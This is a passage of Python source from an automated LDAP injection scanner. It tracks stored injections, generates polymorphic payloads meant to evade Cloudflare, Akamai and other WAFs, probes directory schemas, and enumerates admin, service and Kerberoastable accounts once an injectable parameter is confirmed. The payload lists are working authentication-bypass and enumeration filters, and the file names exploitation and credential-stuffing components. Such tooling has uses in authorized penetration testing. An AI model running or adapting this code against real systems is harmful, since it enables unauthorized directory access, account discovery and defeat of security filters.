        """V14: Record injection with full session snapshot for accurate deferred replay."""
        marker = f"HH_{self._cfg.scan_id[:6]}_{uuid.uuid4().hex[:6]}"
        state  = self.InjectedState(
            endpoint_url    = ep.url,
            parameter       = param,
            payload_raw     = payload_raw,
            technique       = technique,
            timestamp       = now_iso(),
            session_cookies = session_cookies or {},
            csrf_tokens     = csrf_tokens or {},
            marker          = marker,
            session_cookies_snapshot = session_snapshot or {},
            auth_headers_snapshot    = auth_headers_snapshot or {},
        )
        with self._lock:
            self._states.append(state)
            self._injectable_eps.setdefault(ep.url, [])
            if param not in self._injectable_eps[ep.url]:
                self._injectable_eps[ep.url].append(param)
        return marker

    def record_extracted_value(self, attr: str, value: str) -> None:
        with self._lock:
            self._extracted[attr] = value

    def get_extracted(self) -> Dict[str, str]:
        with self._lock:
            return dict(self._extracted)

    def get_injectable_endpoints(self) -> Dict[str, List[str]]:
        with self._lock:
            return dict(self._injectable_eps)

    def probe_deferred_triggers(
        self,
        client: HTTPClient,
        pipeline: DetectionPipeline,
        baselines: Dict[str, Baseline],
        delay: float = 1.0
    ) -> List[Dict[str, Any]]:
        """
        Re-probe all recorded injection states after a configurable delay.
        Used to detect second-order reflections (stored injections).
        Returns list of triggered state dicts.
        """
        triggered: List[Dict[str, Any]] = []
        if not self._states:
            return triggered

        time.sleep(delay)

        with self._lock:
            pending = [s for s in self._states if not s.triggered]

        for state in pending:
            # Find a baseline for this endpoint
            bl: Optional[Baseline] = None
            for k, b in baselines.items():
                if state.endpoint_url in k:
                    bl = b
                    break
            if bl is None:
                continue

            # Re-probe: send a benign wildcard to see if stored marker reflects
            probe_ep = Endpoint(
                url=state.endpoint_url, method="GET",
                params=[state.parameter], source="state_probe",
            )
            probe_data = build_injection_data(probe_ep, state.parameter, "*",
                                              self._cfg.deterministic_suffix)
            # V14: Restore exact session state at injection time
            if state.session_cookies_snapshot:
                _snap_sess = requests.Session()
                _snap_sess.verify = self._cfg.verify_ssl
                _snap_sess.cookies.update(state.session_cookies_snapshot)
                for hk, hv in state.auth_headers_snapshot.items():
                    _snap_sess.headers[hk] = hv
                try:
                    resp = _snap_sess.get(
                        state.endpoint_url,
                        params={state.parameter: "*"},
                        timeout=self._cfg.timeout, allow_redirects=True)
                except Exception:
                    resp = None
                finally:
                    _snap_sess.close()
            else:
                resp = client.send_endpoint(probe_ep, probe_data, phase="injection")
            if resp is None:
                continue

            body = resp.text or ""
            if state.marker in body:
                dummy_pl = Payload(state.payload_raw, "deferred",
                                   state.technique, PayloadTier.TIER6_SECOND_ORDER)
                det = pipeline.run(resp, bl, dummy_pl)
                if det.fired or LDAP_FILTER_REFLECT_RE.search(body) or LDAP_ERRORS_RE.search(body):
                    with self._lock:
                        state.triggered = True
                        state.trigger_resp_class = det.response_class
                    triggered.append({
                        "endpoint_url": state.endpoint_url,
                        "parameter":    state.parameter,
                        "marker":       state.marker,
                        "technique":    state.technique,
                        "det_score":    det.score,
                        "timestamp":    now_iso(),
                    })
                    finding(f"  [STATE] Deferred injection triggered: "
                            f"{state.endpoint_url}:{state.parameter} marker={state.marker}")

        return triggered

    def build_chained_payloads(
        self,
        extracted: Dict[str, str],
        server_type: str = "generic"
    ) -> List[Payload]:
        """
        Build context-aware payloads seeded from previously extracted attribute values.
        E.g., if uid="jsmith" was extracted, generate payloads targeting that user.
        """
        payloads: List[Payload] = []
        uid = extracted.get("uid") or extracted.get("sAMAccountName", "")
        mail = extracted.get("mail", "")
        cn   = extracted.get("cn", "")

        if uid:
            payloads += [
                Payload(f"*(uid={uid})(|(uid=*)",
                        f"Chained: uid={uid} OR bypass",
                        "chain_uid_or", PayloadTier.TIER1_CORE, 10),
                Payload(f"*(|(uid={uid})(uid=admin))",
                        f"Chained: uid={uid} admin equivalence",
                        "chain_uid_admin", PayloadTier.TIER1_CORE, 9),
            ]
        if mail:
            payloads.append(Payload(
                f"*(mail={mail})(|(mail=*)",
                f"Chained: mail={mail} OR bypass",
                "chain_mail_or", PayloadTier.TIER1_CORE, 8))
        if cn:
            payloads.append(Payload(
                f"*(cn={cn})(objectClass=*)",
                f"Chained: cn={cn} objectClass probe",
                "chain_cn_probe", PayloadTier.TIER1_CORE, 8))

        # Server-specific chain payloads
        if server_type == "ad" and uid:
            payloads.append(Payload(
                f"*(sAMAccountName={uid})(adminCount=1)",
                f"Chained AD: {uid} admin flag check",
                "chain_ad_admin", PayloadTier.TIER1_CORE, 9, "any", "ad"))

        return payloads


class PolymorphicPayloadGenerator:
    """
    V6: Dynamic WAF bypass via polymorphic payload generation.

    Generates context-aware mutations that actively evade:
      - Regex WAF signatures (via structural character substitution)
      - Length-based filters (via comment/whitespace injection)
      - Content normalisation (via multi-encoding stacking)
      - Request-level inspection (via header smuggling variants)

    Unlike the static Tier5 list, these are generated at scan-time
    from the survived metacharacter set and the detected WAF profile.
    """

    @staticmethod
    def _hex_structural(text: str) -> str:
        """Hex-encode only LDAP structural chars — avoids triggering plaintext sig."""
        return "".join(f"\\{ord(c):02x}" if c in "()=*|&\\" else c for c in text)

    @staticmethod
    def _hex_structural_upper(text: str) -> str:
        return "".join(f"\\{ord(c):02X}" if c in "()=*|&\\" else c for c in text)

    @staticmethod
    def _ws_pad(text: str) -> str:
        """Insert tab after open paren — some parsers accept it, WAFs miss it."""
        return text.replace("(", "(\t").replace("=", " = ")

    @staticmethod
    def _null_pre_special(text: str) -> str:
        """Insert %00 before structural chars — truncation bypass heuristic."""
        return re.sub(r'([()=*|&\\])', r'%00\1', text)

    @staticmethod
    def _random_case_attrs(text: str) -> str:
        """Randomly case LDAP attribute names to defeat regex WAF signatures."""
        def _mutate(m: "re.Match") -> str:
            return "".join(
                c.upper() if random.random() > 0.5 else c.lower()
                for c in m.group(0)
            )
        return re.sub(r'[a-zA-Z]{3,}', _mutate, text)

    @staticmethod
    def _insert_newline_eq(text: str) -> str:
        return text.replace("=", "=\n", 1)

    @staticmethod
    def _double_url_structural(text: str) -> str:
        rep = {"(": "%2528", ")": "%2529", "*": "%252a",
               "=": "%253d", "|": "%257c", "&": "%2526"}
        return "".join(rep.get(c, c) for c in text)

    @staticmethod
    def _unicode_fullwidth(text: str) -> str:
        return "".join(chr(ord(c)+0xFEE0) if 0x21<=ord(c)<=0x7E else c for c in text)

    @classmethod
    def generate(cls, base_payload: Payload, survived: Set[str],
                 waf_name: str = "Generic", rounds: int = 8) -> List[Payload]:
        """
        Generate up to `rounds` polymorphic bypass variants.
        Strategies are prioritised based on detected WAF profile.
        """
        raw = base_payload.raw
        variants: List[Payload] = []
        seen: Set[str] = {raw}

        # Strategy table: (name, fn)
        base_strategies = [
            ("hex_struct",     cls._hex_structural),
            ("hex_upper",      cls._hex_structural_upper),
            ("ws_pad",         cls._ws_pad),
            ("nl_eq",          cls._insert_newline_eq),
            ("rand_case",      cls._random_case_attrs),
            ("null_special",   cls._null_pre_special),
            ("url_full",       lambda s: quote(s, safe="")),
            ("dbl_url",        lambda s: quote(quote(s, safe=""), safe="")),
            ("dbl_url_struct", cls._double_url_structural),
        ]

        # Cloud/enterprise WAFs: prepend aggressive unicode tricks
        if waf_name.lower() in ("cloudflare", "akamai", "imperva", "aws_waf"):
            strategies = [
                ("unicode_fw", cls._unicode_fullwidth),
                ("cf_dbl_hex", lambda s: "".join(
                    f"%{ord(c):02x}" if c in "()=*|&\\"
                    else c for c in quote(s, safe=""))),
                ("cf_null_mid", lambda s: s[:len(s)//2] + "\x00" + s[len(s)//2:]),
            ] + base_strategies
        else:
            strategies = base_strategies

        for name, fn in strategies[:rounds]:
            try:
                mutated = fn(raw)
                if mutated and mutated != raw and mutated not in seen:
                    specials = {c for c in mutated if c in LDAP_METACHAR_SET}
                    if not specials or specials.issubset(survived):
                        seen.add(mutated)
                        variants.append(Payload(
                            raw=mutated,
                            desc=f"POLY-{name}: {base_payload.desc}",
                            technique=f"{base_payload.technique}_{name}",
                            tier=PayloadTier.TIER5_MUTATION,
                            priority=base_payload.priority - 1,
                        ))
            except Exception:
                pass

        return variants

    @staticmethod
    def header_injection_variants(payload: str) -> Dict[str, str]:
        """
        Generate HTTP header injection variants.
        These headers are commonly forwarded into LDAP filters by proxies/apps.
        """
        return {
            "X-Forwarded-For":     payload,
            "X-Real-IP":           payload,
            "X-Auth-User":         payload,
            "X-Remote-User":       payload,
            "X-Username":          payload,
            "X-LDAP-Filter":       payload,
            "Proxy-Authorization": f"Basic {quote(payload, safe='')}",
        }


class DirectorySchemaProbe:
    """
    V6: Target-aware schema discovery for context-sensitive payload generation.

    Probes the target application to determine which LDAP attributes and
    object classes are active in the directory, then synthesises environment-
    specific payloads that are far more effective than generic pre-baked lists.
    """

    _PROBE_ATTRS_GENERIC = [
        "uid", "cn", "sAMAccountName", "mail", "userPassword",
        "userPrincipalName", "memberOf", "objectClass",
        "givenName", "sn", "telephoneNumber", "department",
        "unixHomeDirectory", "loginShell", "uidNumber", "gidNumber",
        "sshPublicKey", "description",
    ]
    _PROBE_ATTRS_AD = [
        "sAMAccountName", "userPrincipalName", "objectSid", "memberOf",
        "adminCount", "servicePrincipalName", "userAccountControl",
        "pwdLastSet", "badPasswordCount", "lastLogon",
        "msDS-AllowedToActOnBehalfOfOtherIdentity",
        "msDS-SupportedEncryptionTypes",
    ]
    _PROBE_OBJECT_CLASSES = [
        "person", "user", "inetOrgPerson", "organizationalPerson",
        "posixAccount", "shadowAccount", "computer", "group",
        "groupOfNames", "posixGroup",
    ]

    def __init__(self, client: HTTPClient, pipeline: DetectionPipeline,
                 budget: AdaptiveBudgetManager, cfg: ScanConfig):
        self._client   = client
        self._pipeline = pipeline
        self._budget   = budget
        self._cfg      = cfg

    def discover(self, ep: Endpoint, param: str,
                 baseline: Baseline, server_type: str = "generic") -> Dict[str, Any]:
        """
        Run boolean-based schema discovery against a confirmed injectable param.
        Returns dict: {attributes, object_classes, naming_attr, payloads}.
        """
        report: Dict[str, Any] = {
            "attributes":     [],
            "object_classes": [],
            "naming_attr":    "uid",
            "payloads":       [],
        }

        attr_set = (self._PROBE_ATTRS_AD if server_type == "ad"
                    else self._PROBE_ATTRS_GENERIC)

        active_attrs: List[str] = []
        for attr in attr_set:
            if not self._budget.acquire_for_phase("verification"):
                break
            if self._bool_probe(ep, param, f"*({attr}=*)", baseline):
                active_attrs.append(attr)
                verbose(f"    [Schema] attr [{attr}] present")
        report["attributes"] = active_attrs

        active_oc: List[str] = []
        for oc in self._PROBE_OBJECT_CLASSES:
            if not self._budget.acquire_for_phase("verification"):
                break
            if self._bool_probe(ep, param, f"*(objectClass={oc})", baseline):
                active_oc.append(oc)
                verbose(f"    [Schema] objectClass [{oc}] present")
        report["object_classes"] = active_oc

        for naming_candidate in ["sAMAccountName", "uid", "cn", "mail"]:
            if naming_candidate in active_attrs:
                report["naming_attr"] = naming_candidate
                break

        report["payloads"] = self._schema_payloads(
            active_attrs, active_oc, report["naming_attr"], server_type)
        info(f"  Schema probe: {len(active_attrs)} attrs, "
             f"{len(active_oc)} obj-classes, naming={report['naming_attr']}")
        return report

    def _bool_probe(self, ep: Endpoint, param: str,
                    filter_str: str, baseline: Baseline) -> bool:
        pl = Payload(raw=filter_str, desc="schema-probe",
                     technique="bool_enum", tier=PayloadTier.TIER2_BOOLEAN)
        data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
        resp = self._client.send_endpoint(ep, data, phase="verification")
        if resp is None:
            return False
        return self._pipeline.run(resp, baseline, pl).fired

    def _schema_payloads(self, active_attrs: List[str], active_oc: List[str],
                         naming_attr: str, server_type: str) -> List[Payload]:
        payloads: List[Payload] = []
        if active_attrs:
            clause = "".join(f"({a}=*)" for a in active_attrs[:8])
            payloads.append(Payload(
                raw=f"*(|{clause})",
                desc=f"Schema OR bypass ({len(active_attrs)} attrs)",
                technique="schema_bypass", tier=PayloadTier.TIER1_CORE, priority=10))
        if naming_attr:
            payloads += [
                Payload(f"*({naming_attr}=*)",
                        f"Schema naming wildcard ({naming_attr})",
                        "schema_naming", PayloadTier.TIER1_CORE, 10),
                Payload(f"admin)({naming_attr}=*)(x=",
                        f"Schema naming bypass (admin)",
                        "schema_naming_bypass", PayloadTier.TIER1_CORE, 9),
            ]
        sensitive = [a for a in active_attrs if a in (
            "userPassword", "unicodePwd", "shadowPassword",
            "servicePrincipalName",
            "msDS-AllowedToActOnBehalfOfOtherIdentity")]
        if sensitive:
            clause = "".join(f"({s}=*)" for s in sensitive)
            payloads.append(Payload(
                raw=f"*(|{clause})",
                desc=f"Schema sensitive attrs ({', '.join(sensitive[:3])})",
                technique="schema_sensitive", tier=PayloadTier.TIER1_CORE, priority=9))
        return payloads


class LDAPEnumerationEngine:
    """
    V6: Post-confirmation LDAP enumeration via web injection oracle.

    After a CONFIRMED finding, systematically maps the directory by probing
    boolean filters for users, groups, password policies, and service accounts.
    Results are attached to the HandoffFinding exploiter_context block.
    """

    _USER_PROBES = [
        ("all_persons",          "*(objectClass=person)"),
        ("uid_admin",            "*(|(uid=admin)(uid=administrator)(uid=root)(uid=sysadmin))"),
        ("sam_admin",            "*(|(sAMAccountName=Admin*)(sAMAccountName=administrator))"),
        ("service_accounts",     "*(servicePrincipalName=*)"),
        ("ad_disabled",          "*(userAccountControl:1.2.840.113556.1.4.803:=2)"),
        ("ad_no_pwd_req",        "*(userAccountControl:1.2.840.113556.1.4.803:=32)"),
        ("ad_pwd_never_expire",  "*(userAccountControl:1.2.840.113556.1.4.803:=65536)"),
        ("ad_kerberoastable",    "*(servicePrincipalName=*)"),
        ("unix_users",           "*(|(uidNumber=*)(objectClass=posixAccount))"),
        ("ssh_key_users",        "*(sshPublicKey=*)"),
        ("sudo_users",           "*(objectClass=sudoRole)"),
    ]
    _GROUP_PROBES = [
        ("all_groups",        "*(|(objectClass=group)(objectClass=posixGroup)(objectClass=groupOfNames))"),
        ("domain_admins",     "*(|(cn=Domain Admins)(cn=Administrators)(cn=Admin*))"),
        ("enterprise_admins", "*(|(cn=Enterprise Admins)(cn=Schema Admins)(cn=Backup Operators))"),
        ("remote_access",     "*(|(cn=VPN*)(cn=Remote*)(cn=RDP*))"),
    ]
    _POLICY_PROBES = {
        "ad": [
            ("ppolicy_present",   "*(|(msDS-LockoutThreshold=*)(lockoutThreshold=*))"),
            ("fine_grained_pwd",  "*(msDS-PasswordSettingsPrecedence=*)"),
            ("krb5_config",       "*(objectClass=krb5RealmConfig)"),
        ],
        "generic": [
            ("ppolicy_present",  "*(objectClass=pwdPolicy)"),
            ("shadow_accounts",  "*(objectClass=shadowAccount)"),
            ("pwd_min_age",      "*(pwdMinAge=*)"),
        ],
    }

    def __init__(self, client: HTTPClient, pipeline: DetectionPipeline,
                 budget: AdaptiveBudgetManager, cfg: ScanConfig):
        self._client   = client
        self._pipeline = pipeline
        self._budget   = budget
        self._cfg      = cfg

    def enumerate(self, ep: Endpoint, param: str,
                  baseline: Baseline, server_type: str = "generic") -> Dict[str, Any]:
        """Run full enumeration suite. Returns structured results dict."""
        results: Dict[str, Any] = {
            "users":       {},
            "groups":      {},
            "policy":      {},
            "enumerated_at": now_iso(),
            "server_type": server_type,
        }

        info(f"  [Enum] Starting LDAP enumeration on {ep.url}:{param}")

        for name, filt in self._USER_PROBES:
            if not self._budget.acquire_for_phase("verification"):
                break
            results["users"][name] = self._probe(ep, param, filt, baseline)

        for name, filt in self._GROUP_PROBES:
            if not self._budget.acquire_for_phase("verification"):
                break
            results["groups"][name] = self._probe(ep, param, filt, baseline)

        for name, filt in self._POLICY_PROBES.get(server_type,
                                                   self._POLICY_PROBES["generic"]):
            if not self._budget.acquire_for_phase("verification"):
                break
            results["policy"][name] = self._probe(ep, param, filt, baseline)

        positives_users  = sum(1 for v in results["users"].values()  if v)
        positives_groups = sum(1 for v in results["groups"].values() if v)
        info(f"  [Enum] users={positives_users}/{len(self._USER_PROBES)} "
             f"groups={positives_groups}/{len(self._GROUP_PROBES)} TRUE")
        return results

    def _probe(self, ep: Endpoint, param: str,
               filter_str: str, baseline: Baseline) -> bool:
        pl   = Payload(raw=filter_str, desc="enum",
                       technique="bool_enum", tier=PayloadTier.TIER2_BOOLEAN)
        data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
        resp = self._client.send_endpoint(ep, data, phase="verification")
        if resp is None:
            return False
        return self._pipeline.run(resp, baseline, pl).fired


class InjectionEngine:
    """
    Core injection loop with Tier 0 gating and dual-state support.

    For each endpoint:
      1. Run Tier 0 probes (3 requests, free budget)
         → If no signal: mark CANDIDATE, skip full injection
         → If signal: proceed to Tier 1

      2. Run Tier 1 payloads (up to 8, EMA-ordered)
         → Detection pipeline per response
         → On signal: dispatch to FP filter + Verifier (concurrent)

      3. On WAF detection: generate Tier 3 variants from trigger payload

      4. On boolean signal needed: run Tier 2 paired probes

      5. On collab configured: append Tier 4 OOB payloads

    Verification runs concurrently in VerificationPool.
    Main loop continues scanning next endpoint immediately.
    """

    def __init__(self, cfg: ScanConfig,
                 client: HTTPClient,
                 budget: AdaptiveBudgetManager,
                 memory: LearningMemory,
                 pipeline: DetectionPipeline,
                 verifier: ThreeStepVerifier,
                 fp_filter: FalsePositiveFilter,
                 oob: Optional[OOBListener],
                 baselines: Dict[str, Baseline],
                 logger: ScanSessionLogger,
                 # V6 components (optional — injected by orchestrator)
                 state_tracker:   Optional[ExploitStateTracker]         = None,
                 poly_gen:        Optional[PolymorphicPayloadGenerator]  = None,
                 poly_gen_ema:    Optional["PolymorphicBypassGenerator"] = None,
                 schema_probe:    Optional[DirectorySchemaProbe]         = None,
                 enum_engine:     Optional[LDAPEnumerationEngine]        = None,
                 ctx_adaptor:     Optional["TargetAwarePayloadAdaptor"]  = None,
                 # V8 components
                 chained_mutator: Optional["ChainedPayloadMutator"]      = None,
                 cp_memory:       Optional["ControlPlaneMemory"]          = None,
                 ):
        self._cfg      = cfg
        self._client   = client
        self._budget   = budget
        self._memory   = memory
        self._pipeline = pipeline
        self._verifier = verifier
        self._fp       = fp_filter
        self._oob      = oob
        self._baselines= baselines
        self._logger    = logger
        self._fp_count  = 0
        self._sig_count = 0
        self._lock     = threading.Lock()
        # V6 components
        self._state_tracker = state_tracker
        self._poly_gen      = poly_gen      or PolymorphicPayloadGenerator()
        self._poly_gen_ema  = poly_gen_ema   # EMA-learning bypass generator (PolymorphicBypassGenerator)
        self._schema_probe  = schema_probe
        self._enum_engine   = enum_engine
        self._ctx_adaptor   = ctx_adaptor
        # V8 components
        self._chained_mutator = chained_mutator
        self._cp_memory       = cp_memory
        # V11 — Cross-param validator
        self._cross_param_val = CrossParamValidator(client, cfg)
        # V12 — Adaptive payload refiner + target profiler
        self._dpr = DynamicPayloadRefiner(client, pipeline, budget, cfg)
        self._tpe = TargetProfilerEngine(client, pipeline, cfg)
        # V13 — State validator + data extraction probe
        self._sv  = StateValidator(client)
        self._dep_engine: Optional["DataExtractionProbe"] = None  # set from orchestrator
        # V14 — LDAP filter reconstructor + credential stuffing oracle
        self._lfr = LDAPFilterReconstructor(client, cfg, budget)
        self._cso = CredentialStuffingOracle(client, cfg)
        self._pbs = ParenthesisBoundarySolver(client, cfg, budget)
        # Per-endpoint schema cache to avoid re-probing same endpoint
        self._schema_cache: Dict[str, Dict[str, Any]] = {}

    def _get_baseline(self, ep: Endpoint) -> Optional[Baseline]:
        return self._baselines.get(ep.key)


    def _handle_signal(
        self, ep: Endpoint, param: str,
        payload: Payload, baseline: Baseline,
        result: DetectionResult, resp: requests.Response,
        is_header: bool = False,
        server_type: str = "generic",
        framework:   str = "generic"
    ) -> List[HandoffFinding]:
        """[V15 E1/E8/E9] Centralized signal handling with ANY-ONE fast-path."""
        self._memory.mark_success(ep.url, payload.raw)
        with self._lock:
            self._sig_count += 1

        detect_msg(f"  Signal: {ep.url}:{param} "
                   f"payload={payload.raw[:50]!r} "
                   f"score={result.score:.1f} "
                   f"detectors={[s.detector for s in result.signals]}")

        # Control response for FP filter L3
        if is_header:
            ctrl_resp = self._client.send_header(ep, param, "safe_val", phase="verification")
        else:
            ctrl_data = build_safe_data(ep.params, randomize=True)
            ctrl_resp = self._client.send_endpoint(ep, ctrl_data, phase="verification")
        
        ctrl_body = ctrl_resp.text if ctrl_resp else ""

        # Verification — [E1]: pass signals for fast-path evaluation
        if is_header:
            grade = VerificationGrade.CANDIDATE
            v_result = {"grade": grade,
                        "proof": ["Header signal: Manual review recommended"],
                        "step3_hits": 1,
                        "method": "unknown",
                        "confidence": 60}
        else:
            v_result = self._verifier.verify(
                ep, param, payload.raw, baseline,
                signals=result.signals)  # [E1] pass signals
            grade = v_result["grade"]

        # [E8] V15: CANDIDATE findings are surfaced, not suppressed.
        # Previously, REJECTED was the only gate. Now CANDIDATE always
        # passes through to become a reported finding (lower confidence).
        if grade == VerificationGrade.REJECTED:
            verbose(f"  Rejected: {ep.url}:{param}")
            with self._lock:
                self._fp_count += 1
            return []

        # FP filter — skip for fast-path confirmed (direct LDAP error = no FP)
        is_fast_path = v_result.get("fast_path", False)
        if not is_fast_path:
            fp_ok, downgrade, fp_reasons = self._fp.validate(
                ep=ep, param=param, payload=payload,
                baseline=baseline, result=result,
                inj_body=resp.text or "",
                replay_hits=v_result["step3_hits"],
                control_body=ctrl_body,
            )
            if not fp_ok:
                verbose(f"  FP filtered: {fp_reasons[-1] if fp_reasons else 'unknown'}")
                with self._lock:
                    self._fp_count += 1
                return []

            if downgrade and grade == VerificationGrade.CONFIRMED:
                grade = VerificationGrade.PROBABLE
        else:
            # Fast-path: FP filter skipped (direct evidence is conclusive)
            verbose(f"  [E1] Fast-path: FP filter skipped for direct signal")

        hf = self._build_handoff_finding(
            ep=ep, param=param, pl=payload,
            result=result, grade=grade,
            v_result=v_result,
            server_type=server_type,
            framework=framework,
            inj_body=resp.text or "",
        )
        return [hf]

    def _run_tier1_param(
        self, ep: Endpoint, param: str,
        baseline: Baseline,
        server_type: str, framework: str,
        t0_signals_fired: bool = False,
        boundary: Optional[Dict[str, Any]] = None
    ) -> Tuple[List[HandoffFinding], List[InconclusiveFinding]]:
        """[V15 E5] Run Tier 1 with TargetProfilerEngine + autonomous method priority."""
        tpe_profile = None
        payload_limit = self._cfg.max_payloads_tier1
        try:
            tpe_profile  = self._tpe.profile(ep, param, baseline)
            payload_limit = self._tpe.strategy_payload_limit(tpe_profile)
            vprint(f"  [TPE] {ep.url}:{param} strategy={tpe_profile.strategy} limit={payload_limit}")

            # [V15 E5] Autonomous method priority: if TPE says error_visible,
            # surface to operator so they know error-based will be tried first.
            strat = getattr(tpe_profile, "strategy", None)
            if strat == "error":
                verbose(f"  [E5] Auto-strategy: error-based priority (errors visible on target)")
            elif strat == "boolean":
                verbose(f"  [E5] Auto-strategy: blind-boolean priority (stable responses, errors hidden)")
            elif strat == "timing":
                verbose(f"  [E5] Auto-strategy: timing priority (volatile responses, errors hidden)")
        except Exception:
            pass

        payloads = PayloadEngine.build_tier1(
            server_type = server_type,
            framework   = framework,
            context     = ep.context_type,
            survived    = self._client._survived_chars,
            failed      = self._memory.failed_payloads,
            limit       = payload_limit,
        )

        # V6 Enhancement 5: Prepend schema-aware payloads for confirmed injectable endpoints
        ep_key = ep.key
        if (ep_key not in self._schema_cache
                and self._schema_probe
                and self._cfg.schema_probe_enabled
                and t0_signals_fired):
            try:
                schema_report = self._schema_probe.discover(ep, param, baseline, server_type)
                self._schema_cache[ep_key] = schema_report
                schema_payloads = schema_report.get("payloads", [])
                if schema_payloads:
                    payloads = schema_payloads + payloads  # schema payloads go first
                    verbose(f"  [Schema] Injected {len(schema_payloads)} schema-aware payloads for {ep.url}:{param}")
            except Exception as exc:
                verbose(f"  [Schema] Discovery failed: {exc}")

        # V6 Enhancement 3: Inject chained payloads from state tracker
        if self._state_tracker:
            extracted = self._state_tracker.get_extracted()
            if extracted:
                chain_pls = self._state_tracker.build_chained_payloads(extracted, server_type)
                if chain_pls:
                    payloads = chain_pls + payloads
                    verbose(f"  [State] Injected {len(chain_pls)} chained payloads from extracted values")

        payloads = self._memory.sort_by_score(ep.url, payloads)

        found: List[HandoffFinding] = []
        inconclusives: List[InconclusiveFinding] = []
        secondary_sweep: List[Payload] = []
        waf_triggered = False

        consecutive_blocks = 0
        for pl in payloads:
            # Dynamically adapt payload structure to solved boundary depth
            pl_to_send = pl
            if boundary and boundary.get('solved'):
                adapted_raw = adapt_payload_to_boundary(pl.raw, boundary)
                if adapted_raw != pl.raw:
                    pl_to_send = copy.copy(pl)
                    pl_to_send.raw = adapted_raw
                    pl_to_send.desc = f"{pl.desc} [balanced depth {boundary['depth']}]"

            if self._memory.should_skip(pl_to_send.raw):
                continue

            # Circuit Breaker
            if consecutive_blocks >= 5:
                warn(f"Circuit breaker tripped for {ep.url} (5+ consecutive blocks) — skipping endpoint")
                self._logger.log_error(f"circuit_breaker:{ep.key}", "5+ consecutive 403/429")
                break
            if not self._budget.acquire_injection():
                break

            data = build_injection_data(ep, param, pl_to_send.raw, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="injection")
            if resp is None: continue

            # Circuit breaker tracking
            if resp.status_code in (403, 406, 429):
                consecutive_blocks += 1
            else:
                consecutive_blocks = 0

            # OOB check
            oob_hit = bool(self._oob and self._oob.triggered() and pl_to_send.tier == PayloadTier.TIER4_OOB)

            result = self._pipeline.run(resp, baseline, pl_to_send, oob_triggered=oob_hit)

            # Auth redirect detection
            if not result.fired and ep.is_auth_ep:
                resp_nf = self._client.post(ep.url, data=data, auth_state=ep.auth_state,
                                            phase="injection", follow_redirects=False)
                if resp_nf and resp_nf.status_code in (301, 302, 303, 307, 308):
                    loc = resp_nf.headers.get("Location", "")
                    result = DetectionResult(
                        fired=True, score=4.5, signals=[DetectionSignal(detector="ClassTransition", score=4.5, indicator="Auth redirect")],
                        severity=Severity.HIGH, evidence=f"Redirect to {loc}", has_auth_bypass=True)
                    resp = resp_nf

            if not result.fired:
                self._memory.mark_failure(ep.url, pl_to_send.raw)
                if resp.status_code in (403, 406, 429): waf_triggered = True
                continue

            # Signal fired: verified processing
            res_found = self._handle_signal(
                ep=ep, param=param, payload=pl_to_send, baseline=baseline,
                result=result, resp=resp, server_type=server_type, framework=framework)
            found.extend(res_found)

            # V6 Enhancement 3: Record confirmed injections in state tracker
            if self._state_tracker and any(
                    f.verification_grade == VerificationGrade.CONFIRMED.value for f in res_found):
                cookies = {c.name: c.value for c in resp.cookies}
                csrf = self._client.csrf_manager.get_tokens()
                marker = self._state_tracker.record_injection(
                    ep, param, pl_to_send.raw, pl_to_send.technique, cookies, csrf)
                verbose(f"  [State] Recorded confirmed injection marker={marker}")

            # V6 Enhancement 4: Polymorphic WAF bypass generation
            if waf_triggered or self._client.waf_detected:
                # Use PolymorphicPayloadGenerator for richer bypass variants
                poly_variants = self._poly_gen.generate(
                    pl_to_send,
                    self._client._survived_chars,
                    waf_name=self._client.waf_name or "Generic",
                    rounds=8,
                )
                # Also include classic Tier3 for backward compatibility
                t3 = PayloadEngine.build_tier3_waf(pl_to_send, self._client._survived_chars)
                secondary_sweep.extend(poly_variants)
                secondary_sweep.extend(t3)
                verbose(f"  [WAF] Queued {len(poly_variants)} poly + {len(t3)} T3 bypass variants")

            # Emit InconclusiveFinding when WAF blocks confirmations
            if result.fired and not res_found and self._client.waf_detected:
                # Generate header injection recommendations from poly generator
                header_hints = list(PolymorphicPayloadGenerator.header_injection_variants(pl_to_send.raw).keys())
                inconclusive = InconclusiveFinding(
                    endpoint_url   = ep.url,
                    parameter_name = param,
                    signal_fired   = result.signals[0].detector if result.signals else "unknown",
                    reason         = f"WAF ({self._client.waf_name}) blocked all confirmation payloads",
                    payloads_tried = [pl_to_send.raw],
                    recommendation = (
                        f"Manual verification: inject {pl_to_send.raw!r} via Burp Suite "
                        f"with WAF bypass encoding. Target: {ep.url} param: {param}. "
                        f"Also try header injection via: {', '.join(header_hints[:3])}"
                    ),
                )
                inconclusives.append(inconclusive)

            # Circuit breaker
            if any(f.verification_grade == VerificationGrade.CONFIRMED.value for f in res_found):
                break

        # Phase 2: Secondary Sweep for WAF bypasses
        for pl in secondary_sweep:
            if not self._budget.acquire_injection(): break
            data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="injection")
            if resp is None: continue
            result = self._pipeline.run(resp, baseline, pl)
            if result.fired:
                found.extend(self._handle_signal(ep, param, pl, baseline, result, resp,
                                                  is_header=False, server_type=server_type,
                                                  framework=framework))

        # V13: Filter Evasion — if WAF detected and no confirmed finding, try encoded variants
        if not found and self._client.waf_detected:
            base_payloads = [pl.raw for pl in payloads[:5] if pl.tier == PayloadTier.TIER1_CORE]
            evasion_pls   = FilterEvasionEncoder.evasion_payload_objects(base_payloads)
            for epl in evasion_pls[:8]:
                if not self._budget.acquire_injection(): break
                data = build_injection_data(ep, param, epl.raw, self._cfg.deterministic_suffix)
                resp = self._client.send_endpoint(ep, data, phase="injection")
                if resp is None: continue
                result = self._pipeline.run(resp, baseline, epl)
                if result.fired:
                    found.extend(self._handle_signal(
                        ep, param, epl, baseline, result, resp,
                        is_header=False, server_type=server_type, framework=framework))
                    if any(f.verification_grade == VerificationGrade.CONFIRMED.value
                           for f in found):
                        break
                if any(f.verification_grade == VerificationGrade.CONFIRMED.value for f in found):
                    break

        # Tier 5 escalation — only when T0 signalled
        if not found and t0_signals_fired:
            mutations = PayloadEngine.build_tier5_mutated(payloads[:3])
            mutation_validated = 0
            for pl in mutations:
                if not self._budget.acquire_injection():
                    break

                data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
                resp = self._client.send_endpoint(ep, data, phase="injection")
                if resp is None:
                    continue

                result = self._pipeline.run(resp, baseline, pl)
                if not result.fired:
                    self._memory.mark_failure(ep.url, pl.raw)
